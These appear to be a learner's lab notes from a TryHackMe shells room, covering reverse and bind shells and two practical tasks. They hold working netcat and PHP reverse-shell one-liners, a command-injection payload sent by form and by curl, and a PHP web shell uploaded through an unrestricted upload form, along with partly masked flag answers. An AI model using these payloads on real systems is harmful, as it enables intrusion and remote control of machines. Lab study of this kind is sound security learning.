# Shells Overview 




### Reverse Shell 

- listener ```nc -l``` on AttackBox, Lab Machine connects to AttackBox   
- "connect back shell" 


(target) LabMachine machine: 
```bash 
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc ATTACKER_IP ATTACKER_PORT >/tmp/f
```

AttackBox machine: 
```bash 
attacker@kali:~$ nc -lvnp 443
listening on [any] 443 ...
connect to [10.4.99.209] from (UNKNOWN) [10.10.13.37] 59964
To run a command as administrator (user "root"), use "sudo ".
See "man sudo_root" for details.

target@tryhackme:~$
```    
<br />



### Bind Shell 

#### Q: What type of shell opens a specific port on the target for incoming connections from the attacker?
A: bind shell 

#### Q: Listening below which port number requires root access or privileged permissions?
A: 1024

-----------

 
- listener ```nc -l``` on Lab Machine, AttackBox conects to LabMachine  
- can be used when the compromised target does not allow outgoing connections 
- drawback: needs to remain active and listen for connections, which can lead to detection.
- ports below 1024 will require Netcat to be executed with elevated privileges. 



(target) LabMachine machine (10.67.157.95): 
```bash 
ubuntu@tryhackme:~$ rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | bash -i 2>&1 | nc -l 0.0.0.0 8080 > /tmp/f
```

AttackBox machine (10.67.121.47): 
```bash 
root@ip-10-67-121-47:~# pwd 
root@ip-10-67-121-47:~# /root
root@ip-10-67-121-47:~# nc -nv 10.67.157.95 8080
Connection to 10.67.157.95 8080 port [tcp/*] succeeded!
ubuntu@tryhackme:~$ whoami
whoami
ubuntu
ubuntu@tryhackme:~$ id
id
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),20(dialout),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),117(netdev),118(lxd)
ubuntu@tryhackme:~$ sudo -l
sudo -l
Matching Defaults entries for ubuntu on tryhackme:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User ubuntu may run the following commands on tryhackme:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
    (ALL) NOPASSWD: ALL
ubuntu@tryhackme:~$ pwd
pwd
/home/ubuntu
```
<br />






## Task 8: Practical Task 

#### Q: Using a reverse or bind shell, exploit the command injection vulnerability to get a shell. What is the content of the flag saved in the / directory?
A: THM{0f2*************************************}


On target LabMachine (10.65.145.46)

Accessed http://10.65.145.46:8080 via Firefox from AttackBox, clicked thru to the first link which opened 
http://10.65.145.46:8081 with a form vulnerable to Command Injection. 

Added the verbose flag ```-v``` to the following curl command to confirm that the web app is running on PHP - ``` X-Powered-By: PHP/7.4.33```: 
```bash
root@ip-10-65-95-128:~# curl -s http://10.65.145.46:8081 -v             

*   Trying 10.65.145.46:8081...
* Connected to 10.65.145.46 (10.65.145.46) port 8081
> GET / HTTP/1.1
> Host: 10.65.145.46:8081
> User-Agent: curl/8.5.0
> Accept: */*
> 
< HTTP/1.1 200 OK
< Date: Mon, 14 Dec 2026 05:26:14 GMT
< Server: Apache/2.4.54 (Debian)
< X-Powered-By: PHP/7.4.33
< Vary: Accept-Encoding
< Content-Length: 824
< Content-Type: text/html; charset=UTF-8
< 
<!DOCTYPE html>
<html>
    <head>
        <title>
#... 
```

Entered the following Reverse Shell command into the form input field in Firefox (between two semicolons): 
```bash 
;php -r '$sock=fsockopen("10.65.95.128",443);exec("sh <&3 >&3 2>&3");';
```

Was also able to do the same thing with just curl: 
```bash 
curl -i -X POST 'http://10.65.145.46:8081/' 
\ -H 'Content-Type: application/x-www-form-urlencoded' 
\ --data-urlencode 'file=;php -r '\''$sock=fsockopen("10.65.95.128",443);exec("sh <&3 >&3 2>&3");'\'''
```


The AttackBox (10.65.95.128), which already had a netcat listener running, showed me the following, as I was able to gain shell access and retrieve /flag.txt:  
```bash
root@ip-10-65-95-128:~# nc -lvnp 443
Listening on 0.0.0.0 443
Connection received on 10.65.145.46 49638
whoami
www-data
pwd
/var/www/html
ls -la
total 28
drwxr-xr-x 1 www-data www-data 4096 Oct 17  2024 .
drwxr-xr-x 1 root     root     4096 Nov 15  2022 ..
-rwxr-xr-x 1 www-data www-data   63 Oct 17  2024 hello.txt
-rwxr-xr-x 1 www-data www-data 1342 Oct 17  2024 index.php
-rwxr-xr-x 1 www-data www-data  793 Oct 17  2024 style.css
cd /
pwd
/
ls -la
total 88
drwxr-xr-x   1 root root 4096 Oct 18  2024 .
drwxr-xr-x   1 root root 4096 Oct 18  2024 ..
-rwxr-xr-x   1 root root    0 Oct 18  2024 .dockerenv
drwxr-xr-x   1 root root 4096 Oct 18  2024 bin
drwxr-xr-x   2 root root 4096 Sep  3  2022 boot
drwxr-xr-x   5 root root  340 Dec 14 04:29 dev
drwxr-xr-x   1 root root 4096 Oct 18  2024 etc
-rw-r--r--   1 root root   46 Oct 18  2024 flag.txt
drwxr-xr-x   2 root root 4096 Sep  3  2022 home
drwxr-xr-x   1 root root 4096 Nov 15  2022 lib
drwxr-xr-x   2 root root 4096 Nov 14  2022 lib64
drwxr-xr-x   2 root root 4096 Nov 14  2022 media
drwxr-xr-x   2 root root 4096 Nov 14  2022 mnt
drwxr-xr-x   2 root root 4096 Nov 14  2022 opt
dr-xr-xr-x 274 root root    0 Dec 14 04:29 proc
drwx------   1 root root 4096 Nov 15  2022 root
drwxr-xr-x   1 root root 4096 Nov 15  2022 run
drwxr-xr-x   1 root root 4096 Nov 15  2022 sbin
drwxr-xr-x   2 root root 4096 Nov 14  2022 srv
dr-xr-xr-x  13 root root    0 Dec 14 04:29 sys
drwxrwxrwt   1 root root 4096 Oct 18  2024 tmp
drwxr-xr-x   1 root root 4096 Nov 14  2022 usr
drwxr-xr-x   1 root root 4096 Nov 15  2022 var
cat flag.txt

THM{0f2*************************************}
```
<br />




#### Q: Using a web shell, exploit the unrestricted file upload vulnerability and get a shell. What is the content of the flag saved in the / directory?
A: THM{202*************************************} 

Saved the shell.php file locally on the AttackBox machine. Then uploaded it via the form at http://10.65.145.46:8082/ using Firefox (from AttackBox machine).  
```php
<?php
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
```

Navigated to ```http://10.65.145.46:8082/uploads/shell.php``` and took advantage of the ```?cmd=``` query string parameter:  
```bash 
http://10.65.145.46:8082/uploads/shell.php?cmd=whoami 
www-data 

http://10.65.145.46:8082/uploads/shell.php?cmd=ls%20-la%20/ 
total 84
drwxr-xr-x   1 root root 4096 Oct 18  2024 .
drwxr-xr-x   1 root root 4096 Oct 18  2024 ..
-rwxr-xr-x   1 root root    0 Oct 18  2024 .dockerenv
drwxr-xr-x   1 root root 4096 Nov 15  2022 bin
drwxr-xr-x   2 root root 4096 Sep  3  2022 boot
drwxr-xr-x   5 root root  340 Dec 14 04:29 dev
drwxr-xr-x   1 root root 4096 Oct 18  2024 etc
-rw-r--r--   1 root root   46 Oct 18  2024 flag.txt
drwxr-xr-x   2 root root 4096 Sep  3  2022 home
drwxr-xr-x   1 root root 4096 Nov 15  2022 lib
drwxr-xr-x   2 root root 4096 Nov 14  2022 lib64
drwxr-xr-x   2 root root 4096 Nov 14  2022 media
drwxr-xr-x   2 root root 4096 Nov 14  2022 mnt
drwxr-xr-x   2 root root 4096 Nov 14  2022 opt
dr-xr-xr-x 272 root root    0 Dec 14 04:29 proc
drwx------   1 root root 4096 Nov 15  2022 root
drwxr-xr-x   1 root root 4096 Nov 15  2022 run
drwxr-xr-x   1 root root 4096 Nov 15  2022 sbin
drwxr-xr-x   2 root root 4096 Nov 14  2022 srv
dr-xr-xr-x  13 root root    0 Dec 14 04:29 sys
drwxrwxrwt   1 root root 4096 Dec 14 06:13 tmp
drwxr-xr-x   1 root root 4096 Nov 14  2022 usr
drwxr-xr-x   1 root root 4096 Nov 15  2022 var


http://10.65.145.46:8082/uploads/shell.php?cmd=cat%20/flag.txt
THM{202*************************************} 
```












